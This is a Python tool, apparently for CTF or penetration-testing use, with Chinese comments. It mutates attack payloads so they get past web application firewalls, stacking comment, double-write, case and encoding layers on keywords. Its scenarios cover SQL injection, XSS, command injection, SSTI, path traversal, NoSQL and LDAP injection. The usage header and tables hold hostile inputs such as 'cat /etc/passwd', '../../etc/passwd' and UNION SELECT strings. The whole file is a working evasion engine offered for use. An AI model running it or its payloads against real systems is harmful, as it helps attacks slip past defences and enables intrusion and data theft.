#!/usr/bin/env python3
# ============================================================
# CPTF PAYLOAD MUTATE (v1.6.0) — WAF 对抗组合变形引擎（全场景）
# 纪律（用户实战认知固化）：WAF 对抗必须组合变形，禁止单一手法；
# 且不只针对 SQLi——WAF 检测是攻击类型无关的（只认特征模式），
# 绕过能力必须覆盖所有场景：sqli/xss/cmdi/ssti/lfipath/nosql/ldapi。
#
# 层顺序依赖（关键知识，不可乱序）：
#   语义等价（最内层）→ 内连注释 → 双写 → 大小写/空白 → 编码（最外层）
#   编码在最外层：WAF 先解码再检测；编码放内层会被外层变形破坏。
#   语义替换最内层：先换函数/运算符再叠加结构变形。
#
# 实现模型：关键词级组合变形（非整串链式改写）。
#   整串链式改写（SQLMap tamper 式）有致命缺陷：前层把 UNION 改成
#   UN/**/ION 后，后层找不到 UNION，组合全部失配。本引擎先提取 payload
#   关键词，每个关键词独立叠加多层变形，保证组合必然生效。
#
# 场景化设计（v1.6.0 全场景版）：
#   每个场景定义自己的关键词集 / 语义等价表 / 启用的层 / 默认 min_layers。
#   为什么场景要自定义层：不同 payload 的"安全层"不同——
#     NoSQL 的 $gt 大小写敏感，大小写变形反而把 payload 改坏；
#     路径遍历没有注释层；SSTI 的注释是 Jinja {# #} 不是 /**/。
#   引擎核心（组合纪律 + 层顺序依赖）跨场景复用，层实现按场景适配。
#
# 用法:
#   python payload_mutate.py sqli   --payload "UNION SELECT 1,2,3"
#   python payload_mutate.py xss    --payload "<script>alert(1)</script>"
#   python payload_mutate.py cmdi   --payload "cat /etc/passwd"
#   python payload_mutate.py ssti   --payload "{{7*7}}"
#   python payload_mutate.py lfipath --payload "../../etc/passwd"
#   python payload_mutate.py nosql  --payload '{"$gt":""}'
#   python payload_mutate.py ldapi  --payload "*)(uid=*))(|(uid=*"
#   python payload_mutate.py list   # 查看全部场景与层说明
#   --min-layers N（默认按场景，>=2 强制组合）；--json 输出 JSON
# ============================================================
import argparse
import json
import random
import re
import sys

# ---------- 通用层实现 ----------

def kw_comment_slash(kw):
    """内连注释 /**/：UN/**/ION。MySQL/PG 支持词内，SQL Server 不支持。"""
    n = len(kw)
    if n < 4:
        return [f"{kw[:1]}/**/{kw[1:]}"]
    cut = n // 2
    out = [f"{kw[:cut]}/**/{kw[cut:]}"]
    if n >= 6:
        c1, c2 = n // 3, 2 * n // 3
        out.append(f"{kw[:c1]}/**/{kw[c1:c2]}/**/{kw[c2:]}")
    return out

def kw_comment_jinja(kw):
    """Jinja 注释 {# #}：在模板表达式内插注释，词法阶段被剥离。"""
    n = len(kw)
    cut = max(1, n // 2)
    return [f"{kw[:cut]}{{#x#}}{kw[cut:]}"]

def kw_comment_cmdi(kw):
    """Shell 引号拼接：c''at / c""at —— 空引号在 shell 中拼接字符串，等效原词。
    （shell 无行内注释语法，/**/ 会被当路径 glob，是废变体——场景层知识错误修正）"""
    if len(kw) < 2:
        return [kw]
    cut = len(kw) // 2
    return [f"{kw[:cut]}''{kw[cut:]}", f'{kw[:cut]}""{kw[cut:]}']

def kw_doublewrite(kw):
    """双写：UNUNIONION（删一次型过滤删一次后剩原词）。"""
    return [f"{kw}{kw}"]

def kw_case(kw):
    """大小写混合：uNiOn。仅适用于大小写不敏感匹配的场景。"""
    variants = [kw.lower(), kw.upper()]
    if len(kw) >= 4 and kw.isalpha():
        mixed = "".join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(kw))
        variants.append(mixed)
    return variants

def kw_encode_url(kw):
    """首字符 URL 编码：%75nion（依赖后端解码，需实测）。"""
    return [f"%{ord(kw[0]):02X}{kw[1:]}"]

def kw_encode_path(kw):
    """路径编码：../ → %2e%2e%2f（同时覆盖只编码斜杠的变体）。"""
    m = {'.': '%2e', '/': '%2f', '\\': '%5c'}
    full = "".join(m.get(c, c) for c in kw)
    slash_only = "".join('%2f' if c == '/' else c for c in kw)
    return [v for v in {full, slash_only} if v != kw] or [full]

def kw_encode_nosql(kw):
    """NoSQL 编码：$ → %24 或 \\u0024（JS 上下文 $where 可用 unicode 转义）。"""
    if kw.startswith('$'):
        rest = kw[1:]
        return [f"%24{rest}", f"\\u0024{rest}"]
    return kw_encode_url(kw)

# ---------- 场景定义 ----------
# keywords: 显示名 → 匹配正则（在 base 中查找该词出现）
# semantic: (正则, 替换) 表，只取首个命中的规则应用（避免级联破坏）
# layers: 本场景启用的层（键 → 实现函数），顺序即应用顺序
# default_min_layers: 场景默认强制组合层数
# note: 场景适用性说明（诚实纪律）

SCENARIOS = {
    "sqli": {
        "keywords": {
            "UNION": r"\bUNION\b", "SELECT": r"\bSELECT\b", "FROM": r"\bFROM\b",
            "WHERE": r"\bWHERE\b", "SLEEP": r"\bSLEEP\b", "SUBSTRING": r"\bSUBSTRING\b",
            "CONCAT": r"\bCONCAT\b",
        },
        "semantic": [
            (r"\bOR\b", r"||"), (r"\bAND\b", r"&&"),
            (r"\bsubstring\b", r"mid"), (r"\bconcat\b", r"concat_ws"),
            (r"\bsleep\b", r"benchmark(10000000,sha1('a'))"),
            (r"1=1", r"1<2"),
        ],
        "layers": {
            "comment": kw_comment_slash, "doublewrite": kw_doublewrite,
            "case_space": kw_case, "encoding": kw_encode_url,
        },
        "default_min_layers": 3,
        "note": "内连注释 MySQL/PG 支持、SQL Server 不支持；编码依赖后端解码，需实测",
    },
    "xss": {
        "keywords": {
            "SCRIPT": r"\bscript\b", "ALERT": r"\balert\b",
            "ONERROR": r"\bonerror\b", "ONLOAD": r"\bonload\b",
        },
        "semantic": [
            (r"\balert\b", r"confirm"),
            (r"\bonerror\b", r"onmouseover"),
        ],
        "layers": {
            # comment 层移除：/**/ 拆标签名（<scr/**/ipt>）是废变体——HTML 标签名内不允许注释；
            # XSS 的注释正确定位是 JS 语句级（<script>/**/alert(1)</script>），关键词级模型表达不了
            "doublewrite": kw_doublewrite, "case_space": kw_case, "encoding": kw_encode_url,
        },
        "default_min_layers": 3,
        "note": "<script>→<svg onload> 结构替换不入引擎；comment 层移除（/**/ 拆标签名无效，"
                "XSS 注释须 JS 语句级）；编码依赖后端先 URL 解码再反射，需实测",
    },
    "cmdi": {
        "keywords": {
            "CAT": r"\bcat\b", "LS": r"\bls\b", "WHOAMI": r"\bwhoami\b",
            "ID": r"\bid\b", "BASH": r"\bbash\b", "SH": r"\bsh\b",
        },
        "semantic": [],  # cat→tac 是命令替换非等价变形，且后端可用性差异大，交人工
        "layers": {
            "comment": kw_comment_cmdi, "doublewrite": kw_doublewrite,
            "case_space": kw_case, "encoding": kw_encode_url,
        },
        "default_min_layers": 3,
        "note": "无安全等价变形表（cat→tac 属命令替换交人工）；comment 层=引号拼接 c''at（shell 无 /**/ 注释语法）；"
                "大小写层仅 Windows 目标安全（Linux/macOS 命令大小写敏感）",
    },
    "ssti": {
        "keywords": {
            "REQUEST": r"\brequest\b", "CONFIG": r"\bconfig\b",
            "Cycler": r"\bCycler\b", "GLOBAL": r"\bglobal\b",
        },
        "semantic": [
            # 引擎语法切换：Jinja {{}} ↔ Freemarker ${} ↔ EL #{} ↔ ERB <%=%>
            (r"\{\{7\*7\}\}", r"${7*7}"),
            (r"\$\{7\*7\}", r"#{7*7}"),
            (r"<%=7\*7%>", r"{{7*7}}"),
            # 空白/运算符间距变形：WAF 常按 {{7*7}} 精确匹配
            (r"\{\{7\*7\}\}", r"{{ 7 * 7 }}"),
            (r"\{\{\s*7\s*\*\s*7\s*\}\}", r"{{7 *7}}"),
        ],
        "layers": {
            "comment": kw_comment_jinja, "encoding": kw_encode_url,
        },
        "default_min_layers": 2,
        "note": "Jinja {# #} 注释在词法阶段剥离，可插表达式内部；大小写层禁用（模板对象名大小写敏感）",
    },
    "lfipath": {
        "keywords": {
            "DOTDOT": r"\.\./", "DOTDOT_BS": r"\.\.\\", "ETC": r"/etc/",
        },
        "semantic": [
            (r"\.\./", r"....//"),   # Tomcat 历史解析特性
            (r"\.\./", r"..;/"),     # Tomcat/Spring 路径参数特性
        ],
        "layers": {
            "encoding": kw_encode_path,
        },
        "default_min_layers": 2,
        "note": "无注释/大小写层（路径大小写敏感、注释无意义）；....// 与 ..;/ 依赖中间件特性，需实测",
    },
    "nosql": {
        "keywords": {
            "$gt": r"\$gt\b", "$ne": r"\$ne\b", "$where": r"\$where\b",
            "$regex": r"\$regex\b", "$in": r"\$in\b", "$exists": r"\$exists\b",
            # De Morgan 等价变换的产物，保证语义层后仍有可编码关键词
            "$not": r"\$not\b", "$lte": r"\$lte\b", "$eq": r"\$eq\b",
        },
        "semantic": [
            # De Morgan 等价：a>b ⇔ ¬(a≤b)；a≠b ⇔ ¬(a=b)。真等价且自带 WAF 噪声
            # （WAF 只查 $gt/$ne 时，$not:$lte 形态直接绕过其特征库）
            # 替换串不带首尾 {}（与原 payload 外层括号叠加会成双括号）
            (r'"\$gt"\s*:\s*"([^"]*)"', r'"$not":{"$lte":"\1"}'),
            (r'"\$ne"\s*:\s*"([^"]*)"', r'"$not":{"$eq":"\1"}'),
            (r'"\$gt"\s*:\s*null', r'"$not":{"$lte":null}'),
            (r"\$where\b", r"$where:function()"),
        ],
        "layers": {
            "encoding": kw_encode_nosql,
        },
        "default_min_layers": 2,
        "note": "大小写层禁用：MongoDB 操作符大小写敏感，$GT≠$gt 会把 payload 改坏；"
                "语义层用 De Morgan 等价（$gt⇔$not:$lte），编码层对 $ 做 %24/\\u0024",
    },
    "ldapi": {
        "keywords": {
            "UID": r"uid=", "CN": r"cn=", "OBJECTCLASS": r"objectClass=",
            "WILDCARD_END": r"\*\)", "OR_OPEN": r"\(\|\(",
        },
        "semantic": [
            (r"\)\(", r") ("),       # LDAP 过滤器组件间允许空格，打破 )\(| 型正则
            (r"(?<==)\*", r"**"),    # 值侧通配符加倍：uid=** 仍匹配全部，且更吵
        ],
        "layers": {
            "case_space": kw_case, "encoding": kw_encode_url,
        },
        "default_min_layers": 2,
        "note": "属性名大小写不敏感（AD/多数 LDAP）→ 大小写层安全；注释层禁用（LDAP 无注释语法）",
    },
}

# ---------- 组合引擎 ----------
def apply_semantic(payload, table, rng):
    """只取首个命中的语义规则（避免级联破坏：如 ../ 先变 ....// 再被 ..;/ 二次改坏）。"""
    applicable = [(pat, repl) for pat, repl in table if re.search(pat, payload, flags=re.I)]
    if not applicable:
        return payload, False
    pat, repl = rng.choice(applicable)
    return re.sub(pat, repl, payload, flags=re.I), True


def mutate(base, scenario, min_layers, count, seed):
    cfg = SCENARIOS[scenario]
    rng = random.Random(seed)
    layer_names = list(cfg["layers"].keys())
    results = []
    seen = set()
    attempts = 0

    while len(results) < count and attempts < count * 30:
        attempts += 1
        # 语义层（最内层，整句级，随机取一个规则）
        payload, semantic_used = apply_semantic(base, cfg["semantic"], rng)
        # 提取本轮生效的关键词（在语义变换后的 payload 上）
        active = {name: pat for name, pat in cfg["keywords"].items()
                  if re.search(pat, payload, flags=re.I)}
        if not active:
            continue
        # 随机选层：关键词层采样数受 min_layers 下限约束；不足部分由语义层补足
        # （lfipath/nosql 只有 1 个关键词层，第 2 层来自 semantic 等价替换）
        n_kw_layers = rng.randint(min(min_layers, len(layer_names)), len(layer_names))
        chosen = rng.sample(layer_names, n_kw_layers)
        # 编码必须最后应用（层顺序依赖）：编码字节 %55 必须连续，
        # 若先编码再插注释 → %55/**/NION 废变体（后端按字节解码即废）。
        # 冒烟曾漏检：单 seed 下 sample 顺序恰好正确，需跨 seed 断言（见 smoke 21）。
        chosen.sort(key=lambda n: 1 if n == "encoding" else 0)
        used = set()
        # 关键词级独立叠加：外层关键词、内层变形——前层改写不影响后层匹配，
        # 保证组合必然生效（整串/逐层串行模式会失配，见文件头说明）
        for kw_name, pat in list(active.items()):
            m = re.search(pat, payload, flags=re.I)
            if not m:
                continue
            orig = m.group(0)
            deformed = orig
            kw_used = set()
            for name in chosen:
                fn = cfg["layers"][name]
                variants = fn(deformed)
                if not variants:
                    continue
                cand = rng.choice(variants)
                if cand != deformed:
                    deformed = cand
                    kw_used.add(name)
            if deformed != orig:
                payload = payload[:m.start()] + deformed + payload[m.end():]
                used.update(kw_used)
        if semantic_used:
            used.add("semantic")
        if len(used) >= min_layers and payload != base and payload not in seen:
            seen.add(payload)
            results.append({"payload": payload, "layers": sorted(used)})
    return results


def list_scenarios():
    lines = ["场景（WAF 检测攻击类型无关 → 绕过能力覆盖全场景）:"]
    for name, cfg in SCENARIOS.items():
        kws = ", ".join(cfg["keywords"].keys())
        lines.append(f"  {name}: 层={list(cfg['layers'].keys())} 默认min_layers={cfg['default_min_layers']}")
        lines.append(f"      关键词: {kws}")
        lines.append(f"      {cfg['note']}")
    lines.append("")
    lines.append("层顺序依赖（不可乱序）: 语义(最内) → 注释 → 双写 → 大小写/空白 → 编码(最外)")
    return "\n".join(lines)


def main():
    p = argparse.ArgumentParser(description="CPTF WAF 对抗组合变形引擎（全场景，禁止单一手法）")
    sub = p.add_subparsers(dest="cmd", required=True)
    for t in SCENARIOS:
        q = sub.add_parser(t)
        q.add_argument("--payload", required=True)
        q.add_argument("--min-layers", type=int, default=None,
                       help="强制组合层数下限（默认按场景，单一手法=裸奔）")
        q.add_argument("--count", type=int, default=20)
        q.add_argument("--seed", type=int, default=20261109)
        q.add_argument("--json", action="store_true")
    l = sub.add_parser("list")
    l.set_defaults(cmd="list")
    args = p.parse_args()

    if args.cmd == "list":
        print(list_scenarios())
        return 0

    cfg = SCENARIOS[args.cmd]
    min_layers = args.min_layers if args.min_layers is not None else cfg["default_min_layers"]
    if min_layers < 2:
        print("拒绝：min-layers >= 2。WAF 对抗必须组合变形，单一手法=裸奔。")
        return 2
    # 可用层数 = 关键词层 + 语义层（semantic 是整句级独立层，有等价表即存在）
    available = len(cfg["layers"]) + (1 if cfg["semantic"] else 0)
    if min_layers > available:
        print(f"拒绝：{args.cmd} 场景可用组合层 = {available}"
              f"（关键词层: {', '.join(cfg['layers'].keys()) or '无'}"
              f"{' + 语义层' if cfg['semantic'] else ''}），min-layers={min_layers} 超出。"
              f"该场景组合深度受 payload 语法限制，可用 --min-layers {available}。")
        return 2

    results = mutate(args.payload, args.cmd, min_layers, args.count, args.seed)
    if not results:
        print(f"0 个变体产出。payload 需包含 {args.cmd} 关键词，如 "
              f"{', '.join(list(cfg['keywords'].keys())[:4])}（list 查看全部）。")
        return 1
    if args.json:
        print(json.dumps({"type": args.cmd, "base": args.payload,
                          "min_layers": min_layers, "variants": results}, ensure_ascii=False, indent=2))
    else:
        print(f"# {args.cmd} 组合变形（base: {args.payload}，min_layers={min_layers}，共 {len(results)} 个）")
        for i, r in enumerate(results, 1):
            print(f"{i:3d}. {' + '.join(r['layers'])}")
            print(f"     {r['payload']}")
        print(f"\n场景说明: {cfg['note']}")
        print("纪律: 变体需在目标实测确认；编码层依赖后端解码，不确认不提交。")
    return 0


if __name__ == "__main__":
    sys.exit(main())
